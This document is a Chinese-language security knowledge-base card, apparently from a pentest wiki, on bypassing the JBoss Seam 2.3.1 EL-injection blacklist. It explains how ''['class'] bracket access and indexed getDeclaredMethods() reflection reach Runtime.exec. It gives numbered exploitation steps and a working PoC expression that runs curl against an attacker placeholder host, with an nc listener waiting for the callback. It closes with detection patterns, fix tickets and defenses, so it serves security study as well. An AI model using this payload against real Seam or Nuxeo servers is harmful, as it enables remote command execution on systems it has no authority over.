---
id: web-java-expression-jboss-seam-blacklist-array-index-class-forname-bypass
title: JBoss Seam 2.3.1 EL 黑名单绕过：用 ''['class'] 数组下标取 Class 替代 .getClass()/.class.，getDeclaredMethods()[15]/[7] 索引反射调用 Runtime.exec
type: scenario
domain: web
path: web/java/expression
technique: jboss-seam-blacklist-array-index-class-method-array-reflection-bypass
tags:
- java
- el-injection
- jboss
- seam
- blacklist-bypass
- expression-injection
- reflection
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1396
  verified_at: '2026-12-19T22:50:08+08:00'
  notes: 已对照原文 blacklist.properties 清单与 payload 核对 ''['class'] 方括号取 Class 与 getDeclaredMethods()[15]/[7] 索引反射；原文 [15]/[7] 笔误已在卡内注明；受影响版本原文未给
url: /docs/web/java/expression/web-java-expression-jboss-seam-blacklist-array-index-class-forname-bypass/
draft: false
kb_aliases:
- Seam EL 黑名单绕过
- Seam 2.3.1 blacklist.properties 绕过
- EL 数组下标取 class
- forName 黑名单绕过
- getDeclaredMethods 索引反射
- EL 方括号访问 class 绕过
- Seam blacklist 绕过
---

## 一句话结论

JBoss Seam 2.3.1 的 EL 黑名单（`org/jboss/seam/blacklist.properties`：`.getClass(`、`.class.`、`.addRole(`、`.getPassword(`、`.removeRole(`、`session['class']`）只是对表达式做子串匹配。利用 Java EL 的方括号属性访问，`''['class']` 就能取到 String 的 Class（等价 `"".getClass()`），表达式文本却不含被禁子串；再 `.forName('java.lang.Runtime')` 拿到 Runtime，用 `getDeclaredMethods()[15]`（`exec(java.lang.String)`）与 `[7].invoke(null)`（`getRuntime()`）按数组索引反射调用，最终 `Runtime.exec` 执行命令。

## 原理

- **黑名单内容与机制**：Seam 2.3.1 的 `org/jboss/seam/blacklist.properties` 列了 `.getClass(`、`.class.`、`.addRole(`、`.getPassword(`、`.removeRole(`、`session['class']`，对 EL 表达式字符串做子串匹配。因此 `"".getClass().forName("java.lang.Runtime")` 与 `session['class']` 这类常见反射起手会被拦住。
- **方括号属性访问绕过**：EL 允许对对象做下标/属性访问。对 String 字面量 `''` 写 `''['class']` 等价于读它的 `class` 属性（即 `getClass()`），但表达式文本里既没有 `.getClass(` 也没有 `.class.`，也不是 `session['class']`，不命中黑名单；随后 `.forName('java.lang.Runtime')` 得到 Runtime 类。
- **不写方法名的反射调用**：用 `getDeclaredMethods()` 返回 `Method[]` 再下标取方法，避免在表达式里出现 `getDeclaredMethod('...')` 的字符串参数。JDK 8 下 Runtime 类的方法数组里 `[15]` 是 `exec(java.lang.String)`、`[7].invoke(null)` 返回 `getRuntime()` 单例；于是 `getDeclaredMethods()[15].invoke(getDeclaredMethods()[7].invoke(null), 'curl ...')` 完成执行。
- **为何成立**：这是「字符串子串黑名单 vs 表达式语言语义」的对抗——EL 的方括号访问、数组下标和方法数组索引都是合法语法，语义等价而字符串形态不同；后续修复也只是继续往黑名单加 `.forName(` 等子串，属于同一思路。
- **在完整链中的位置**：该 payload 放在 `directoryNameForPopup` 参数值里，经 Seam `actionMethod` 双重 EL 评估被执行（见关联卡）。

## 触发条件

- 存在 EL 注入（可控制被求值的 EL 文本）的 Seam 2.3.1 上下文（如内置该版本 Seam 的 Nuxeo 8），且防护仅依赖上述 `blacklist.properties` 子串黑名单（尚未含 `.forName(`）；
- 目标 EL 实现（JBoss EL）支持 `''['class']` 这类方括号取属性；
- 方法数组索引 `[15]`/`[7]` 依赖 JDK 8 的 Runtime 类，其他 JDK 需先枚举序号。

## 利用步骤

1. 确认 EL 注入点（如 Seam `actionMethod` 双重 EL），先以 `.getClass()`/`.class.` 式 payload 确认被黑名单拦截。
2. 改用 `''['class']`：`''['class'].forName('java.lang.Runtime')`。
3. 枚举方法索引：`''['class'].forName('java.lang.Runtime').getDeclaredMethods()[i]`（借回显、报错或副作用确认 `[7]`=getRuntime、`[15]`=exec）。
4. 组合执行：`''['class'].forName('java.lang.Runtime').getDeclaredMethods()[15].invoke(''['class'].forName('java.lang.Runtime').getDeclaredMethods()[7].invoke(null),'curl <attacker>:<port>')`。
5. 监听回连或观察命令效果。

## PoC

```text
''['class'].forName('java.lang.Runtime').getDeclaredMethods()[15].invoke(''['class'].forName('java.lang.Runtime').getDeclaredMethods()[7].invoke(null),'curl <attacker>:9898')
```

- 原文把该表达式放进 `directoryNameForPopup` 参数值、经 Seam `actionMethod` 双重 EL 评估触发（完整请求见 [[web-java-expression-jboss-seam-actionmethod-safeactions-double-el-evaluation-rce]]）；回连端 `nc -lvp 9898` 收到 `curl` 的 `GET / HTTP/1.1` 即成功。
- 对照：`"".getClass().forName("java.lang.Runtime")` 与 `session['class']` 被黑名单拦截。

## 变体与关联

- 关联：[[web-java-expression-jboss-seam-cve-2010-1871-actionoutcome-el-injection]]（其原理段只把 `""["class"]` 作为未经原文验证的绕黑名单思路提及；本卡则是 Seam 2.3.1 黑名单原文内容 + `''['class']` + 方法索引反射的完整已验证 payload）。
- 关联：[[web-java-expression-jboss-seam-actionmethod-safeactions-double-el-evaluation-rce]]（该 payload 的触发入口）。
- 同类「黑名单下反射 Runtime.exec」绕过：[[web-generic-ssti-beetl-static-class-reflect-runtime-blacklist-bypass]]。
- 修复：NXP-24606 在 blacklist 追加 `.forName(`、`.createValueExpression(`、`.createMethodExpression(`，使 `''['class'].forName(` 也被拦截；根治仍是 NXP-24604 不再对用户输入的 actionMethod 求值 EL。
- 变体：`['class']` 可换其他等价属性访问写法；用 `getDeclaredMethods()[i]` 而非 `getDeclaredMethod('exec', ...)` 可避免方法名出现在字符串里；方法序号随 JDK 版本不同。

## 检测与防御

- 检测：请求参数或日志中出现 `['class']`、`getDeclaredMethods()`、`forName(`、`['getRuntime']` 等组合，尤其是与 `#{`/`%23{` 同现；同一来源先出现被黑名单拒绝的 `getClass()`/`.class.` 尝试、随后换成方括号写法。
- 防御：升级含 NXP-24606 与 NXP-24604 的 Nuxeo/Seam 版本；不要把字符串黑名单当 EL 注入的防护，应禁止用户输入进入 EL 求值（根因处禁用 actionMethod/actionOutcome 处理或用白名单与沙箱）；WAF 可拦截 `%23{`/`#{` 与 `['class']`、`forName(` 的组合。
